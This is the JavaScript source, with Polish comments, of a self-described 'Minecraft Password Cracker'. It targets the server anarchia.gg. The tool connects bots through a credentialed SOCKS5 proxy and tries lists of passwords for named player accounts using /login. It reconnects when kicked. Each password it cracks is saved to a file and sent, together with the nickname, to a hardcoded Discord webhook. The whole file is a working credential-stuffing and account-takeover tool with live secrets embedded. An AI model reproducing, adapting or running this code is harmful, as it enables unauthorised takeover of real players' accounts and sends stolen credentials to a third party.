const mineflayer = require('mineflayer');
const fs = require('fs');
const axios = require('axios');
const { SocksClient } = require('socks');
const dns = require('dns').promises;

// Globalny sygnał zatrzymania dla wszystkich instancji
let GLOBAL_STOP = false;
let GLOBAL_LIMIT_NOTIFIED = false;

class MinecraftPasswordCracker {
    constructor() {
        this.serverHost = 'anarchia.gg';
        this.serverPort = 25565;
        this.accountsFile = 'nowe_nicki_z_haslami_wygenerowane.txt';
        this.resultsFile = 'cracked_accounts.txt';
        this.webhookUrl = 'https://discord.com/api/webhooks/1431654225301082165/wD9SxudCKVQAChSxpIcaR53mUs0bwdwK48ETcGLlUrqG6jusX2sLeimgaDcGaYdTkSKf';

        // Proxy (SOCKS5) konfiguracja – domyślnie włączona z podanym adresem
        this.useProxy = true;
        // Format: host:port@username:password
        this.socks5ProxyString = process.env.SOCKS5_PROXY || 'res.geonix.com:10000@703cc2a01a400cd8:SFyx5tcT';
        this.socksTimeout = 15000;
        
        // Statystyki
        this.totalAccounts = 0;
        this.crackedAccounts = 0;
        this.failedAccounts = 0;
        this.premiumAccounts = 0;
        
        // Flagi
        this.bot = null;
        this.currentNick = null;
        this.currentPasswords = [];
        this.passwordIndex = 0;
        this.connectedOnce = false;
        this.isLoggedIn = false;
        this.waitingForResponse = false;
        this.shouldStop = false;
        this.limitNotified = false; // lokalna flaga (nieużywana do globalnego stopu)
    }

    log(message) {
        const timestamp = new Date().toLocaleTimeString();
        console.log(`[${timestamp}] ${message}`);
    }

    parseSocksProxyString(str) {
        try {
            // Wspierane formaty:
            // 1) host:port@username:password  (np. res.geonix.com:10000@user:pass)
            // 2) host:port:username:password  (niektórzy dostawcy używają samych ':')
            // 3) host:port                     (auth przez whitelist IP)
            str = String(str || '').trim();
            if (!str) throw new Error('Pusty ciąg proxy');

            if (str.includes('@')) {
                const [hostPortRaw, credsRaw] = str.split('@');
                const hostPort = String(hostPortRaw || '').trim();
                const creds = String(credsRaw || '').trim();
                const [hostRaw, portStrRaw] = hostPort.split(':');
                const host = String(hostRaw || '').trim();
                const portStr = String(portStrRaw || '').trim();
                const [usernameRaw, passwordRaw] = creds.split(':');
                const username = String(usernameRaw || '').trim();
                const password = String(passwordRaw || '').trim();
                const port = Number(portStr);
                if (!host || !port) throw new Error('Brak host/port');
                return { host, port, username, password };
            }

            const parts = str.split(':').map(s => s.trim());
            if (parts.length === 4) {
                const [host, portStr, username, password] = parts;
                const port = Number(portStr);
                if (!host || !port) throw new Error('Brak host/port');
                return { host, port, username, password };
            }

            if (parts.length === 2) {
                const [host, portStr] = parts;
                const port = Number(portStr);
                if (!host || !port) throw new Error('Brak host/port');
                // No-auth (IP whitelist)
                return { host, port, username: '', password: '' };
            }

            throw new Error('Nieprawidłowy format SOCKS5 proxy');
        } catch (e) {
            this.log(`❌ Błąd parsowania proxy: ${e.message}`);
            return null;
        }
    }

    async resolveMinecraftDestination() {
        const host = this.serverHost.trim();
        // Spróbuj SRV: _minecraft._tcp.<host>
        try {
            const srv = await dns.resolveSrv(`_minecraft._tcp.${host}`);
            if (Array.isArray(srv) && srv.length > 0) {
                // Wybierz pierwszy rekord (można rozbudować o priorytet/weight)
                const r = srv[0];
                const destHost = r.name;
                const destPort = r.port;
                this.log(`🔎 SRV wykryty: ${host} -> ${destHost}:${destPort}`);
                // Preferuj IPv4 jeśli możliwe (część proxy nie wspiera IPv6)
                try {
                    const ipv4 = await dns.lookup(destHost, { family: 4 });
                    if (ipv4 && ipv4.address) {
                        this.log(`🌐 DNS A: ${destHost} -> ${ipv4.address}`);
                        return { host: ipv4.address, port: destPort };
                    }
                } catch (_) {}
                return { host: destHost, port: destPort };
            }
        } catch (e) {
            // Brak SRV lub błąd — użyj domyślnego host/port
            this.log(`ℹ️ Brak SRV dla ${host} (lub błąd: ${e.message}). Używam ${host}:${this.serverPort}`);
        }
        // Fallback do domyślnego: spróbuj IPv4
        try {
            const ipv4 = await dns.lookup(host, { family: 4 });
            if (ipv4 && ipv4.address) {
                this.log(`🌐 DNS A: ${host} -> ${ipv4.address}`);
                return { host: ipv4.address, port: this.serverPort };
            }
        } catch (_) {}
        return { host, port: this.serverPort };
    }

    async createProxiedSocket() {
        const cfg = this.parseSocksProxyString(this.socks5ProxyString);
        if (!cfg) throw new Error('Brak prawidłowej konfiguracji proxy');
        this.log(`🧦 SOCKS5 przez ${cfg.host}:${cfg.port} (user: ${cfg.username || 'no-auth'})`);
        const dest = await this.resolveMinecraftDestination();
        const info = await SocksClient.createConnection({
            proxy: {
                host: cfg.host,
                port: cfg.port,
                type: 5,
                ...(cfg.username ? { userId: cfg.username } : {}),
                ...(cfg.password ? { password: cfg.password } : {})
            },
            command: 'connect',
            destination: {
                host: dest.host,
                port: dest.port
            },
            timeout: this.socksTimeout
        });
        return info.socket; // net.Socket już zestawiony do serwera przez proxy
    }

    reasonToText(reason) {
        try {
            if (!reason) return '';
            if (typeof reason === 'string') return reason;
            if (typeof reason === 'object') {
                let out = '';
                if (reason.text) out += reason.text;
                if (Array.isArray(reason.extra)) {
                    out += reason.extra.map(e => (e && e.text) ? e.text : '').join('');
                }
                return out || JSON.stringify(reason);
            }
            return String(reason);
        } catch (_) {
            return String(reason);
        }
    }

    loadAccounts() {
        try {
            const data = fs.readFileSync(this.accountsFile, 'utf8');
            const lines = data.split('\n').filter(line => line.trim());
            const accounts = [];

            lines.forEach((line, index) => {
                line = line.trim();
                if (!line.includes(':')) {
                    this.log(`❌ Błędny format w linii ${index + 1}: ${line}`);
                    return;
                }

                const [nick, passwordsStr] = line.split(':', 2);
                const passwords = passwordsStr.split(',').map(p => p.trim());

                accounts.push({
                    nick: nick.trim(),
                    passwords: passwords
                });
            });

            this.totalAccounts = accounts.length;
            this.log(`📁 Załadowano ${this.totalAccounts} kont do sprawdzenia`);
            return accounts;

        } catch (error) {
            this.log(`❌ Błąd podczas ładowania kont: ${error.message}`);
            return [];
        }
    }

    async connectToServer(username) {
        return new Promise((resolve) => {
            const setup = async () => {
                try {
                    this.log(`🔌 Łączenie z ${this.serverHost}:${this.serverPort} jako ${username}`);
                    const botOptions = {
                        username: username,
                        version: '1.19.4', // Wersja dla anarchia.gg
                        auth: 'offline', // Cracked server
                        host: this.serverHost,
                        port: this.serverPort
                    };

                    if (this.useProxy) {
                        // Użyj własnej funkcji connect z SOCKS5
                        delete botOptions.host;
                        delete botOptions.port;
                        botOptions.connect = async (client) => {
                            try {
                                const socket = await this.createProxiedSocket();
                                client.setSocket(socket);
                                client.emit('connect');
                            } catch (err) {
                                this.log(`❌ Błąd SOCKS5: ${err.message}`);
                                client.emit('error', err);
                            }
                        };
                    }

                    this.bot = mineflayer.createBot(botOptions);

        // Event handlers
        this.bot.once('login', () => {
            this.log(`✅ Połączono z serwerem jako ${username}`);
            this.connectedOnce = true;
            resolve(true);
        });

        this.bot.on('kicked', (reason, loggedIn) => {
            const text = this.reasonToText(reason).toLowerCase();
            this.log(`👢 Wykopany: ${text || reason}`);
            if (text.includes('limit kont') || text.includes('limit')) {
                this.log('🚫 LIMIT KONT — zatrzymuję');
                this.shouldStop = true;
                GLOBAL_STOP = true;
                try { this.bot?.quit(); } catch (_) {}
            }
        });

        this.bot.once('end', (reason) => {
            const text = this.reasonToText(reason);
            this.log(`🔌 Rozłączono: ${text || 'Nieznany powód'}`);
            const low = (text || '').toLowerCase();
            if (low.includes('limit kont') || low.includes('limit')) {
                this.log('🚫 LIMIT KONT — zatrzymuję');
                this.shouldStop = true;
                GLOBAL_STOP = true;
            }
            if (!this.connectedOnce) {
                resolve(false);
            } else {
                // Bot był już połączony, więc próbuj reconnect
                this.handleDisconnect();
            }
        });

                this.bot.once('error', (err) => {
                    this.log(`❌ Błąd połączenia: ${err.message}`);
                    if (!this.connectedOnce) {
                        resolve(false);
                    }
                });

                this.bot.on('message', (message) => {
                    this.handleChatMessage(message.toString());
                });

                // Timeout dla połączenia
                setTimeout(() => {
                    if (!this.connectedOnce) {
                        this.log(`⏰ Timeout połączenia`);
                        if (this.bot) {
                            this.bot.quit();
                        }
                        resolve(false);
                    }
                }, 10000); // 10 sekund timeout

                } catch (error) {
                    this.log(`❌ Błąd tworzenia bota: ${error.message}`);
                    resolve(false);
                }
            };

            setup();
        });
    }

    handleChatMessage(message) {
        this.log(`💬 Chat: ${message}`);

        // Sprawdzanie odpowiedzi na login
        if (message.includes('Zostałeś pomyślnie zalogowany!')) {
            this.log(`🎉 SUKCES! Hasło znalezione!`);
            this.isLoggedIn = true;
            this.waitingForResponse = false;
            this.saveCrackedAccount();
            this.sendWebhookNotification();
            return;
        }

        if (message.includes('Wprowadzono błędne hasło!')) {
            this.log(`❌ Błędne hasło: ${this.currentPasswords[this.passwordIndex]}`);
            this.waitingForResponse = false;
            setTimeout(() => this.tryNextPassword(), 1000);
            return;
        }

        if (message.includes('Limit kont') || message.toLowerCase().includes('limit')) {
            this.log(`🚫 LIMIT KONT! Kończenie pracy...`);
            this.shouldStop = true;
            GLOBAL_STOP = true;
            try { this.bot?.quit(); } catch (_) {}
            return;
        }

        // Inne komunikaty mogą oznaczać że bot został wyrzucony
        this.waitingForResponse = false;
    }

    async sendLoginCommand(password) {
        try {
            if (!this.bot || this.bot.ended) {
                return false;
            }

            const command = `/login ${password}`;
            this.log(`🔑 Próbuję hasło: ${password}`);
            
            this.waitingForResponse = true;
            this.bot.chat(command);
            
            return true;

        } catch (error) {
            this.log(`❌ Błąd wysyłania komendy: ${error.message}`);
            return false;
        }
    }

    async tryNextPassword() {
        if (this.isLoggedIn || this.shouldStop) {
            return;
        }

        this.passwordIndex++;

        if (this.passwordIndex >= this.currentPasswords.length) {
            this.log(`❌ Skończone hasła dla ${this.currentNick}`);
            return false;
        }

        // Sprawdź czy bot jest nadal połączony
        if (!this.bot || this.bot.ended) {
            this.log(`⏳ Bot rozłączony - czekam na automatyczny reconnect...`);
            return;
        }

        await this.sendLoginCommand(this.currentPasswords[this.passwordIndex]);
        return true;
    }

    handleDisconnect() {
        if (this.isLoggedIn || this.shouldStop) {
            return;
        }

        this.log(`🔄 Bot rozłączony - rozpoczynam automatyczny reconnect...`);
        
        // Uruchom reconnect w tle
        setTimeout(async () => {
            await this.continuousReconnect();
        }, 3000);
    }

    async continuousReconnect() {
        while (!this.isLoggedIn && !this.shouldStop && !GLOBAL_STOP && this.passwordIndex < this.currentPasswords.length) {
            this.log(`🔄 Próbuję reconnect do ${this.currentNick}...`);

            if (await this.connectToServer(this.currentNick)) {
                this.log(`✅ Reconnect udany! Kontynuuję próby haseł...`);
                // Kontynuuj z aktualnym hasłem
                await this.sendLoginCommand(this.currentPasswords[this.passwordIndex]);
                return;
            }

            this.log(`❌ Reconnect nieudany, czekam 3 sekundy...`);
            await this.sleep(3000);
        }
    }

    async reconnectWithRetries(username, maxRetries = 3) {
        for (let attempt = 1; attempt <= maxRetries; attempt++) {
            if (GLOBAL_STOP || this.shouldStop) {
                this.log('🛑 Globalny stop — przerywam reconnect');
                return false;
            }
            this.log(`🔄 Próba reconnect ${attempt}/${maxRetries}`);

            if (this.bot && !this.bot.ended) {
                try {
                    this.bot.quit();
                } catch (e) {}
            }

            await this.sleep(3000);

            if (GLOBAL_STOP || this.shouldStop) {
                return false;
            }
            if (await this.connectToServer(username)) {
                return true;
            }
        }

        this.log(`❌ Nie udało się reconnect po ${maxRetries} próbach`);
        return false;
    }

    async crackAccount(account) {
        this.currentNick = account.nick;
        this.currentPasswords = account.passwords;
        this.passwordIndex = 0;
        this.connectedOnce = false;
        this.isLoggedIn = false;
        this.waitingForResponse = false;

        this.log(`🎯 Rozpoczynam łamanie konta: ${this.currentNick}`);
        this.log(`📝 Liczba haseł do sprawdzenia: ${this.currentPasswords.length}`);

        // Pierwsza próba połączenia
        if (GLOBAL_STOP) return 'LIMIT';
        if (!(await this.connectToServer(this.currentNick))) {
            // Jeśli nie udało się połączyć, próbuj reconnect
            if (GLOBAL_STOP || !(await this.reconnectWithRetries(this.currentNick))) {
                this.log(`❌ Konto ${this.currentNick} prawdopodobnie premium - pomijam`);
                this.premiumAccounts++;
                return false;
            }
        }

        // Rozpocznij próby haseł
        await this.sendLoginCommand(this.currentPasswords[this.passwordIndex]);

        // Czekaj na zakończenie lub sukces
        return new Promise((resolve) => {
            const checkStatus = () => {
                if (this.isLoggedIn) {
                    this.log(`🎉 Konto ${this.currentNick} złamane!`);
                    resolve(true);
                    return;
                }

                if (this.shouldStop || GLOBAL_STOP) {
                    resolve('LIMIT');
                    return;
                }

                if (this.passwordIndex >= this.currentPasswords.length) {
                    this.log(`❌ Wszystkie hasła sprawdzone dla ${this.currentNick}`);
                    this.failedAccounts++;
                    resolve(false);
                    return;
                }

                if (!this.bot || this.bot.ended) {
                    if (this.connectedOnce) {
                        // Bot został wyrzucony, próbuj reconnect
                        this.reconnectWithRetries(this.currentNick).then(success => {
                            if (success && this.passwordIndex < this.currentPasswords.length) {
                                this.sendLoginCommand(this.currentPasswords[this.passwordIndex]);
                                setTimeout(checkStatus, 1000);
                            } else {
                                this.failedAccounts++;
                                resolve(false);
                            }
                        });
                        return;
                    } else {
                        this.failedAccounts++;
                        resolve(false);
                        return;
                    }
                }

                setTimeout(checkStatus, 1000);
            };

            setTimeout(checkStatus, 2000); // Daj czas na pierwszą próbę
        });
    }

    saveCrackedAccount() {
        try {
            const password = this.currentPasswords[this.passwordIndex];
            const timestamp = new Date().toLocaleString();
            const result = `[${timestamp}] ${this.currentNick}:${password}\n`;

            fs.appendFileSync(this.resultsFile, result);
            this.log(`💾 Zapisano: ${this.currentNick}:${password}`);
            this.crackedAccounts++;

        } catch (error) {
            this.log(`❌ Błąd zapisywania: ${error.message}`);
        }
    }

    async sendWebhookNotification() {
        try {
            const password = this.currentPasswords[this.passwordIndex];

            const embed = {
                title: '🎉 KONTO ZŁAMANE!',
                color: 0x00ff00,
                fields: [
                    { name: 'Nick', value: this.currentNick, inline: true },
                    { name: 'Hasło', value: password, inline: true },
                    { name: 'Serwer', value: 'anarchia.gg', inline: true }
                ],
                timestamp: new Date().toISOString(),
                footer: { text: 'Minecraft Password Cracker' }
            };

            const data = { embeds: [embed] };

            const response = await axios.post(this.webhookUrl, data);
            if (response.status === 204) {
                this.log(`📡 Webhook wysłany pomyślnie`);
            }

        } catch (error) {
            this.log(`❌ Błąd webhook: ${error.message}`);
        }
    }

    async sendLimitWebhookNotification() {
        try {
            const embed = {
                title: '🛑 LIMIT KONT',
                color: 0xff0000,
                description: 'Serwer zablokował logowanie — wszystkie boty zatrzymane.',
                fields: [
                    { name: 'Serwer', value: `${this.serverHost}:${this.serverPort}`, inline: true },
                ],
                timestamp: new Date().toISOString(),
                footer: { text: 'Minecraft Password Cracker' }
            };

            const data = { embeds: [embed] };
            await axios.post(this.webhookUrl, data).catch(() => {});
            this.log('📡 Webhook: LIMIT KONT wysłany');
        } catch (error) {
            this.log(`❌ Błąd webhook LIMIT: ${error.message}`);
        }
    }

    printStatistics() {
        this.log('='.repeat(50));
        this.log('📊 STATYSTYKI KOŃCOWE:');
        this.log(`🎯 Sprawdzone konta: ${this.totalAccounts}`);
        this.log(`🎉 Złamane konta: ${this.crackedAccounts}`);
        this.log(`❌ Nieudane konta: ${this.failedAccounts}`);
        this.log(`💎 Premium konta: ${this.premiumAccounts}`);
        this.log('='.repeat(50));
    }

    sleep(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }

    async run() {
        this.log('🚀 Uruchamianie Minecraft Password Cracker');
        this.log(`🎯 Serwer: ${this.serverHost}:${this.serverPort}`);

        const accounts = this.loadAccounts();
        if (accounts.length === 0) {
            this.log('❌ Brak kont do sprawdzenia');
            return;
        }

        try {
            const CONCURRENCY = 1;
            this.totalAccounts = accounts.length;

            let index = 0;
            let stopAll = false;
            const activePromises = [];
            const workers = new Map(); // promise -> worker instance

            const launchWorker = (account, i) => {
                const worker = new MinecraftPasswordCracker();
                // Skopiuj konfigurację
                worker.serverHost = this.serverHost;
                worker.serverPort = this.serverPort;
                worker.resultsFile = this.resultsFile;
                worker.webhookUrl = this.webhookUrl;
                worker.accountsFile = this.accountsFile;

                this.log(`\n📋 Konto ${i + 1}/${accounts.length}: ${account.nick}`);

                const p = worker.crackAccount(account)
                    .then((result) => {
                        if (result === 'LIMIT') {
                            stopAll = true;
                            GLOBAL_STOP = true;
                            this.log('🚫 Osiągnięto limit kont - zatrzymuję wszystkie boty');
                            if (!this.limitNotified) {
                                this.limitNotified = true;
                                this.sendLimitWebhookNotification().catch(() => {});
                            }
                        } else if (result === true) {
                            this.crackedAccounts++;
                        } else {
                            // false: nieudane lub premium
                            if (worker.premiumAccounts > 0) {
                                this.premiumAccounts++;
                            } else {
                                this.failedAccounts++;
                            }
                        }
                    })
                    .catch((error) => {
                        this.log(`❌ Błąd crackowania dla ${account.nick}: ${error.message}`);
                        this.failedAccounts++;
                    })
                    .finally(() => {
                        try {
                            if (worker.bot && !worker.bot.ended) {
                                worker.bot.quit();
                            }
                        } catch (e) {}
                        const idx = activePromises.indexOf(p);
                        if (idx >= 0) activePromises.splice(idx, 1);
                        workers.delete(p);
                    });

                activePromises.push(p);
                workers.set(p, worker);
            };

            while ((index < accounts.length || activePromises.length > 0) && !stopAll && !GLOBAL_STOP) {
                // Uruchamiaj nowe zadania do limitu równoległości
                while (activePromises.length < CONCURRENCY && index < accounts.length && !stopAll && !GLOBAL_STOP) {
                    launchWorker(accounts[index], index);
                    index++;
                    // Lekki odstęp między startami, by nie wywołać flooda
                    await this.sleep(2000);
                    if (GLOBAL_STOP) break;
                }

                if (activePromises.length > 0) {
                    await Promise.race(activePromises);
                    // Jeśli wykryto LIMIT, zakończ wszystkie aktywne boty
                    if (stopAll || GLOBAL_STOP) {
                        GLOBAL_STOP = true;
                        for (const worker of workers.values()) {
                            try {
                                worker.shouldStop = true;
                                if (worker.bot && !worker.bot.ended) {
                                    worker.bot.quit();
                                }
                            } catch (e) {}
                        }
                        if (!GLOBAL_LIMIT_NOTIFIED && !this.limitNotified) {
                            GLOBAL_LIMIT_NOTIFIED = true;
                            this.limitNotified = true;
                            this.sendLimitWebhookNotification().catch(() => {});
                        }
                        break;
                    }
                }
            }

        } catch (error) {
            this.log(`❌ Nieoczekiwany błąd: ${error.message}`);
        } finally {
            this.printStatistics();
            process.exit(0);
        }
    }
}

// Obsługa Ctrl+C
process.on('SIGINT', () => {
    console.log('\n⚠️ Przerwano przez użytkownika');
    process.exit(0);
});

// Uruchomienie bota
const cracker = new MinecraftPasswordCracker();
cracker.run().catch(error => {
    console.error('❌ Krytyczny błąd:', error);
    process.exit(1);
});